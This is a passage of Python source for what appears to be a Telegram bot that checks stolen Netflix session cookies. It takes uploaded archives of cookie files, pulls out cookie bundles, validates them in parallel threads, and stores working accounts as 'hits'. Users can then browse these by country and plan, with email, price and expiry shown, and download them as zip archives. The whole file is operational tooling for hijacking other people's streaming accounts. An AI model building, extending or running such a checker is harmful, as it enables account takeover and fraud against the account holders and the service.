    eta_str = str(timedelta(seconds=int(eta_sec))) if checked > 0 else "Estimating..."
    ping_str = f"{ping_ms:.1f} ms" if ping_ms is not None else "N/A"
    return (
        f"{spinner} <b>NextGen Checking Engine</b> <code>{job_id}</code>\n"
        f"<code>[{bar}]</code> <b>{pct:.1f}%</b> ({checked}/{total})\n"
        f"• Region: <b>{REGION_LABEL}</b> | Ping: <b>{ping_str}</b>\n"
        f"• Speed: <b>{cpm:.1f} CPM</b> | ETA: <b>{eta_str}</b>\n"
        f"• Compute: <code>{COMPUTE_PLAN_NAME}</code> (<b>{THREADS}T</b>)\n"
        f"• Vault: <code>{VAULT_DIR}</code> | Active Hits: <b>{hits}</b>"
    )


def format_account_card(rec: dict, idx: int, total: int) -> str:
    links_txt = "\n".join(f"• <a href=\"{url}\">{label}</a>" for label, url in rec.get("links", []))
    links_block = f"\n🔗 <b>NF Links:</b>\n{links_txt}" if links_txt else ""
    return (
        f"━━━━━━━━━━━━━━━━━━ ({idx + 1}/{total})\n"
        f"👤 User: <code>{_escape_html(rec['user'])}</code>\n"
        f"📧 Email: <code>{_escape_html(rec['email'])}</code>\n"
        f"🚩 Country: {_escape_html(rec['country_display'])}\n"
        f"💳 Plan: <code>{_escape_html(rec['plan'])}</code>\n"
        f"💰 Price: <code>{_escape_html(rec['price'])}</code>\n"
        f"📅 Created: {_escape_html(rec['created'])}\n"
        f"⏳ Expiry: {_escape_html(rec['expiry'])}\n"
        f"🎬 Quality: <code>{_escape_html(rec['quality'])}</code>\n"
        f"🟢 Status: {_escape_html(rec['status'])}"
        f"{links_block}\n"
        "━━━━━━━━━━━━━━━━━━"
    )


def account_nav_keyboard(cty: str, plan_key: str, idx: int, total: int, acc_id: str) -> InlineKeyboardMarkup:
    prev_idx = (idx - 1) % total
    next_idx = (idx + 1) % total
    rows = [
        [
            InlineKeyboardButton("⬅️ Back", callback_data=f"accnav:{cty}:{plan_key}:{prev_idx}"),
            InlineKeyboardButton("Next ➡️", callback_data=f"accnav:{cty}:{plan_key}:{next_idx}"),
        ]
    ]
    if API_ID and API_HASH:
        rows.append([InlineKeyboardButton("Developer (API Auth)", callback_data=f"devauth:{acc_id}")])
    rows.append([
        InlineKeyboardButton("🌐 Countries", callback_data="back:cty"),
        InlineKeyboardButton("💳 Plans", callback_data=f"cty:{cty}"),
        InlineKeyboardButton("Developer Link", url=DEV_URL),
    ])
    return InlineKeyboardMarkup(rows)


async def run_check_job(app: Application, chat_id: int, input_path: Path, job_id: str) -> None:
    loop = asyncio.get_running_loop()
    work_dir = WORK_DIR / job_id
    work_dir.mkdir(parents=True, exist_ok=True)
    config, _ = load_config()
    config["nftoken"] = NFTOKEN_MODE

    started_at = time.monotonic()
    status_msg = await app.bot.send_message(
        chat_id,
        render_progress_ui(job_id, 0, 1, 0, started_at, None, 0),
        parse_mode=ParseMode.HTML,
    )

    state = {"checked": 0, "total": 0, "hits": 0, "done": False, "records": [], "zip_path": None}

    def _worker():
        files = []
        if input_path.suffix.lower() == ".zip":
            files = safe_extract_zip(input_path, work_dir / "extracted")
        elif input_path.suffix.lower() in {".txt", ".json"}:
            files = [input_path]
        bundles = []
        for f in files:
            try:
                bundles.extend(extract_netflix_cookie_bundles(f.read_text(encoding="utf-8", errors="ignore")))
            except Exception:
                continue
        state["total"] = len(bundles)
        hits = []
        with ThreadPoolExecutor(max_workers=THREADS) as pool:
            futs = [pool.submit(check_single_bundle, b, config) for b in bundles]
            for fut in futs:
                state["checked"] += 1
                try:
                    res = fut.result()
                    if res:
                        hits.append(res)
                        state["hits"] = len(hits)
                except Exception:
                    continue
        db = load_db()
        for rec in hits:
            db["accounts"][rec["id"]] = rec
        save_db(db)
        zip_path = None
        if hits:
            zip_path = ZIPS_DIR / f"hits_{job_id}.zip"
            with zipfile.ZipFile(zip_path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                for rec in hits:
                    p = Path(rec["file_path"])
                    if p.exists():
                        zf.write(p, arcname=f"{rec['country']}/{rec['plan_key']}/{p.name}")
        state["records"] = hits
        state["zip_path"] = zip_path
        state["done"] = True

    worker_fut = loop.run_in_executor(None, _worker)
    frame = 0
    while not worker_fut.done():
        frame += 1
        ping_ms = await loop.run_in_executor(None, measure_ping_ms)
        try:
            await status_msg.edit_text(
                render_progress_ui(job_id, state["checked"], state["total"], state["hits"], started_at, ping_ms, frame),
                parse_mode=ParseMode.HTML,
            )
        except Exception:
            pass
        await asyncio.sleep(1.5)

    await worker_fut
    ping_ms = await loop.run_in_executor(None, measure_ping_ms)
    try:
        await status_msg.edit_text(
            render_progress_ui(job_id, state["checked"], state["total"], state["hits"], started_at, ping_ms, frame + 1)
            + "\n✅ <b>Scan Complete</b>",
            parse_mode=ParseMode.HTML,
        )
    except Exception:
        pass
    if state["zip_path"] and Path(state["zip_path"]).exists():
        with open(state["zip_path"], "rb") as zf:
            await app.bot.send_document(chat_id, document=zf, filename=Path(state["zip_path"]).name)
    shutil.rmtree(work_dir, ignore_errors=True)
    with JOB_LOCK:
        ACTIVE_JOBS.pop(job_id, None)


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    ping_ms = await asyncio.get_running_loop().run_in_executor(None, measure_ping_ms)
    ping_txt = f"{ping_ms:.1f} ms" if ping_ms is not None else "N/A"
    await update.message.reply_text(
        f"🚀 <b>NextGen Netflix Bot</b> ({REGION_LABEL} • {ping_txt})\n"
        f"Compute: <code>{COMPUTE_PLAN_NAME}</code> (<b>{THREADS}T</b>)\n"
        f"Vault: <code>{VAULT_DIR}</code>\n"
        "Commands: /accounts, /stats, /zip, /auth, /help",
        parse_mode=ParseMode.HTML,
    )


async def cmd_help(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    await update.message.reply_text(
        "/accounts — browse /vault/hits with Back & Next\n"
        "/stats — ping, CPM, compute & vault counts\n"
        "/zip — latest hits archive\n"
        "/auth — authenticate developer API_ID & API_HASH",
        parse_mode=ParseMode.HTML,
    )


async def cmd_stats(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    accs = await asyncio.get_running_loop().run_in_executor(None, scan_vault_hits_structure)
    ping_ms = await asyncio.get_running_loop().run_in_executor(None, measure_ping_ms)
    ping_txt = f"{ping_ms:.1f} ms" if ping_ms is not None else "N/A"
    by_plan = {}
    for a in accs.values():
        by_plan[a["plan"]] = by_plan.get(a["plan"], 0) + 1
    lines = [
        f"Region: <b>{REGION_LABEL}</b> | Ping: <b>{ping_txt}</b>",
        f"Compute: <code>{COMPUTE_PLAN_NAME}</code> (<b>{THREADS}T</b>)",
        f"Vault: <code>{VAULT_DIR}</code> | Hits: <b>{len(accs)}</b>",
    ]
    for k, v in sorted(by_plan.items()):
        lines.append(f"• {k}: <b>{v}</b>")
    await update.message.reply_text("\n".join(lines), parse_mode=ParseMode.HTML)


async def cmd_zip(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    zips = sorted(ZIPS_DIR.glob("hits_*.zip"), key=lambda p: p.stat().st_mtime, reverse=True)
    if not zips:
        await update.message.reply_text("No hits zip generated yet.")
        return
    with open(zips[0], "rb") as f:
        await update.message.reply_document(document=f, filename=zips[0].name)


async def cmd_accounts(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    accs = await asyncio.get_running_loop().run_in_executor(None, scan_vault_hits_structure)
    if not accs:
        await update.message.reply_text(f"No active accounts found in {VAULT_DIR}.")
        return
    countries = sorted({a["country"] for a in accs.values()})
    buttons = [[InlineKeyboardButton(f"{country_code_to_flag(c)} {c}".strip(), callback_data=f"cty:{c}")] for c in countries[:30]]
    await update.message.reply_text("Select country:", reply_markup=InlineKeyboardMarkup(buttons))


async def cmd_auth(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return
    if not API_ID or not API_HASH:
        await update.message.reply_text("API_ID or API_HASH missing in Render env.")
        return
    sess_file = STORE_DIR / f"dev_session_{update.effective_user.id}.txt"
    if STRING_SESSION and not sess_file.exists():
        sess_file.write_text(STRING_SESSION, encoding="utf-8")
        await update.message.reply_text("Loaded STRING_SESSION from Render env. You can still send a phone number (+1...) to re-auth.")
    uid = update.effective_user.id
    AUTH_SESSIONS[uid] = {"step": "phone"}
    await update.message.reply_text("Send phone number in international format (+1...).")


async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return
    doc = update.message.document
    if not doc:
        return
    ext = Path(doc.file_name or "").suffix.lower()
    if ext not in {".zip", ".txt", ".json"}:
        await update.message.reply_text("Send .zip, .txt, or .json only.")
        return
    job_id = f"{int(time.time())}_{doc.file_unique_id[:6]}"
    local_path = UPLOADS_DIR / f"{job_id}{ext}"
    tg_file = await doc.get_file()
    await tg_file.download_to_drive(custom_path=str(local_path))
    with JOB_LOCK:
        ACTIVE_JOBS[job_id] = local_path
    asyncio.create_task(run_check_job(context.application, update.effective_chat.id, local_path, job_id))


async def handle_auth_text(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    uid = update.effective_user.id
    state = AUTH_SESSIONS.get(uid)
    if not state:
        return
    text = (update.message.text or "").strip()
    if state["step"] == "phone":
        client = TelegramClient(StringSession(), API_ID, API_HASH)
        await client.connect()
        sent = await client.send_code_request(text)
        AUTH_SESSIONS[uid] = {"step": "code", "client": client, "phone": text, "hash": sent.phone_code_hash}
        await update.message.reply_text("Code sent. Reply with the login code.")
    elif state["step"] == "code":
        client: TelegramClient = state["client"]
        try:
            await client.sign_in(state["phone"], text, phone_code_hash=state["hash"])
            (STORE_DIR / f"dev_session_{uid}.txt").write_text(client.session.save(), encoding="utf-8")
            await client.disconnect()
            AUTH_SESSIONS.pop(uid, None)
            await update.message.reply_text("Authenticated. Session saved to persistent store.")
        except Exception as e:
            await update.message.reply_text(f"Auth error: {e}")


async def on_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    await q.answer()
    data = q.data or ""
    accs = await asyncio.get_running_loop().run_in_executor(None, scan_vault_hits_structure)

    if data.startswith("cty:"):
        cty = data.split(":", 1)[1]
        plans = sorted({a["plan_key"] for a in accs.values() if a["country"] == cty})
        buttons = [[InlineKeyboardButton(ALLOWED_PLANS[p], callback_data=f"pln:{cty}:{p}")] for p in plans if p in ALLOWED_PLANS]
        await q.edit_message_text(f"Country: <b>{cty}</b> — select plan:", parse_mode=ParseMode.HTML, reply_markup=InlineKeyboardMarkup(buttons))

    elif data.startswith("pln:"):
        _, cty, plan_key = data.split(":", 2)
        matching = [a for a in accs.values() if a["country"] == cty and a["plan_key"] == plan_key]
        if not matching:
            await q.edit_message_text("No accounts in this bucket.")
            return
        rec = matching[0]
        await q.edit_message_text(
            format_account_card(rec, 0, len(matching)),
            parse_mode=ParseMode.HTML,
            reply_markup=account_nav_keyboard(cty, plan_key, 0, len(matching), rec["id"]),
        )

    elif data.startswith("accnav:"):
        _, cty, plan_key, idx_str = data.split(":", 3)
        matching = [a for a in accs.values() if a["country"] == cty and a["plan_key"] == plan_key]
        if not matching:
            await q.edit_message_text("No accounts in this bucket.")
            return
        idx = int(idx_str) % len(matching)
        rec = matching[idx]
        await q.edit_message_text(
            format_account_card(rec, idx, len(matching)),
            parse_mode=ParseMode.HTML,
            reply_markup=account_nav_keyboard(cty, plan_key, idx, len(matching), rec["id"]),
        )

    elif data == "back:cty":
        countries = sorted({a["country"] for a in accs.values()})
        if not countries:
            await q.edit_message_text(f"No active accounts found in {VAULT_DIR}.")
            return
        buttons = [[InlineKeyboardButton(f"{country_code_to_flag(c)} {c}".strip(), callback_data=f"cty:{c}")] for c in countries[:30]]
        await q.edit_message_text("Select country:", reply_markup=InlineKeyboardMarkup(buttons))

    elif data.startswith("devauth:"):
        acc_id = data.split(":", 1)[1]
        uid = q.from_user.id
        sess_file = STORE_DIR / f"dev_session_{uid}.txt"
        session_str = ""
        if sess_file.exists():
            session_str = sess_file.read_text(encoding="utf-8").strip()
        elif STRING_SESSION:
            session_str = STRING_SESSION
            sess_file.write_text(session_str, encoding="utf-8")
        if not session_str:
            await q.message.reply_text("Run /auth or set STRING_SESSION in Render env first.")
            return
        client = TelegramClient(StringSession(session_str), API_ID, API_HASH)
        await client.connect()
        me = await client.get_me()
        await client.disconnect()
        await q.message.reply_text(f"Developer session active: <code>{me.id}</code> for account <code>{acc_id}</code>.", parse_mode=ParseMode.HTML)


async def _start_render_port_server() -> asyncio.AbstractServer:
    async def _handle_client(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        try:
            await reader.read(1024)
            body = json.dumps({"status": "ok", "region": REGION_LABEL, "compute": COMPUTE_PLAN_NAME, "threads": THREADS}).encode("utf-8")
            resp = (
                b"HTTP/1.1 200 OK\r\n"
                b"Content-Type: application/json\r\n"
                + f"Content-Length: {len(body)}\r\n".encode("ascii")
                + b"Connection: close\r\n\r\n"
                + body
            )
            writer.write(resp)
            await writer.drain()
        except Exception:
            pass
        finally:
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:
                pass

    server = await asyncio.start_server(_handle_client, host="0.0.0.0", port=PORT)
    return server


async def _vault_watcher(app: Application) -> None:
    while True:
        await asyncio.sleep(30)
        try:
            await asyncio.get_running_loop().run_in_executor(None, scan_vault_hits_structure)
        except Exception:
            pass


async def post_init(app: Application) -> None:
    app.bot_data["health_server"] = await _start_render_port_server()
    app.bot_data["vault_watcher"] = asyncio.create_task(_vault_watcher(app))
    await app.bot.set_my_commands([
        BotCommand("start", "Start bot & region info"),
        BotCommand("accounts", "Browse /vault/hits with Back/Next"),
        BotCommand("stats", "Ping, CPM & compute stats"),
        BotCommand("zip", "Download latest hits zip"),
        BotCommand("auth", "Developer API auth"),
        BotCommand("help", "Command list"),
    ])


async def post_shutdown(app: Application) -> None:
    watcher = app.bot_data.get("vault_watcher")
    if watcher:
        watcher.cancel()
        try:
            await watcher
        except asyncio.CancelledError:
            pass
    srv = app.bot_data.get("health_server")
    if srv:
        srv.close()
        await srv.wait_closed()


def main() -> None:
    if not BOT_TOKEN:
        raise RuntimeError("BOT_TOKEN is required")
    create_base_folders()
    scan_vault_hits_structure()
    app = Application.builder().token(BOT_TOKEN).post_init(post_init).post_shutdown(post_shutdown).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_help))
    app.add_handler(CommandHandler("stats", cmd_stats))
    app.add_handler(CommandHandler("zip", cmd_zip))
    app.add_handler(CommandHandler("accounts", cmd_accounts))
    app.add_handler(CommandHandler("auth", cmd_auth))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_auth_text))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
